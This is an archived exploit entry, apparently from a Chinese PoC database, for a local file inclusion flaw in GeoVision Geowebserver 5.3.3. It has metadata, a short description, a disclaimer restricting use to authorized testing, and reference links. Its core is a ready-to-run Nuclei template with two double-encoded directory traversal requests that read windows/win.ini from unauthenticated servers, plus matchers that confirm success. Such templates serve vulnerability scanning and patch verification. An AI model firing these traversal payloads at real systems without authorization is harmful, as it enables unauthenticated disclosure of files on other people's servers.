---
title: 'geowebserver-lfi: GeoVision Geowebserver 5.3.3 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: geovision
product: GeoVision Geowebserver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/geovision-geowebserver-lfi.yaml
biupoc_url: https://poc.biu.life/ti/hX3V-hk6908BcTSZd_QyJb8N2S5wyBLzO7ttaSiiq7IgQEccrrFYbqlbt2iY_swrnsGXGn5GCxj1wiphIpkL1pvlasZZr83M0JAaoPDgegH3
references:
- https://www.vulncheck.com/advisories/geovision-geowebserver-local-file-inclusion
- https://www.exploit-db.com/exploits/50211
- https://nvd.nist.gov/vuln/detail/CVE-2021-47795
- https://github.com/advisories/GHSA-6m8f-gxf8-jq76
- https://access.redhat.com/security/cve/cve-2021-47795
- https://www.tenable.com/cve/CVE-2021-47795
- https://app.opencve.io/cve/?vendor=geovision
- https://www.geovision.com.tw/cyber_security.php
- https://docs.escape.tech/documentation/platform/vulnerabilities/geovision_geowebserver_lfi_xss/
- https://cve.imfht.com/detail/CVE-2021-47795?lang=en
---

# geowebserver-lfi: GeoVision Geowebserver 5.3.3 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hX3V-hk6908BcTSZd_QyJb8N2S5wyBLzO7ttaSiiq7IgQEccrrFYbqlbt2iY_swrnsGXGn5GCxj1wiphIpkL1pvlasZZr83M0JAaoPDgegH3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GeoVision Geowebserver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GeoVision Geowebserver 5.3.3 allows remote unauthenticated attackers to disclose the content of locally stored files via local file inclusion.

## PoC

```yaml
id: geowebserver-lfi

info:
  name: GeoVision Geowebserver 5.3.3 - Local File Inclusion
  author: madrobot
  severity: high
  description: GeoVision Geowebserver 5.3.3 allows remote unauthenticated attackers to disclose the content of locally stored files via local file inclusion.
  reference:
    - https://packetstormsecurity.com/files/163860/geovisiongws533-lfixssxsrfexec.txt
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: packetstorm,geowebserver,lfi,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/Visitor//%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fwindows%5Cwin.ini"
      - "{{BaseURL}}/Visitor/bin/WebStrings.srf?file=..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fwindows/win.ini&obj_name=aaa"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
        part: body

      - type: status
        status:
          - 200
# digest: 490a00463044022039d57e83ca3aca98b077fe61ecc3e27d02b25e496c9fbca53cb9cec1053f63e502203a106940b52584a7b8ef795c290a942cdf373cd1ecc6efe941a366f192902157:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_geowebserver-lfi-geovision-geowebserver-5-3-3-local-file-inclusion.yaml`](../../pocs/2025/2025_geowebserver-lfi-geovision-geowebserver-5-3-3-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/geovision-geowebserver-lfi.yaml
- https://www.vulncheck.com/advisories/geovision-geowebserver-local-file-inclusion
- https://www.exploit-db.com/exploits/50211
- https://nvd.nist.gov/vuln/detail/CVE-2021-47795
- https://github.com/advisories/GHSA-6m8f-gxf8-jq76
- https://access.redhat.com/security/cve/cve-2021-47795
- https://www.tenable.com/cve/CVE-2021-47795
- https://app.opencve.io/cve/?vendor=geovision
- https://www.geovision.com.tw/cyber_security.php
- https://docs.escape.tech/documentation/platform/vulnerabilities/geovision_geowebserver_lfi_xss/
- https://cve.imfht.com/detail/CVE-2021-47795?lang=en
